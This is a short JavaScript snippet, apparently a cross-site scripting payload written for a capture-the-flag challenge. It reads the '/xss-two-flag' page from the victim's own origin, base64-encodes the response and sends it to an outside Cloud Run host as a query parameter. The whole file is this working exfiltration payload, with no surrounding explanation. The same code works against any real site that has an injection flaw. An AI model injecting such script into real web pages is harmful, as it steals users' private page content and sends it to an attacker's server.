var xhr = new XMLHttpRequest();
xhr.open("GET", location.origin + "/xss-two-flag", true);
xhr.onload = function () {
  var req = new XMLHttpRequest();
  req.open(
    "GET",
    "https://store-js-808630243113.europe-west1.run.app/?message=" +
      encodeURIComponent(btoa(xhr.responseText)),
    true
  );
  req.send();
};
xhr.send(null);
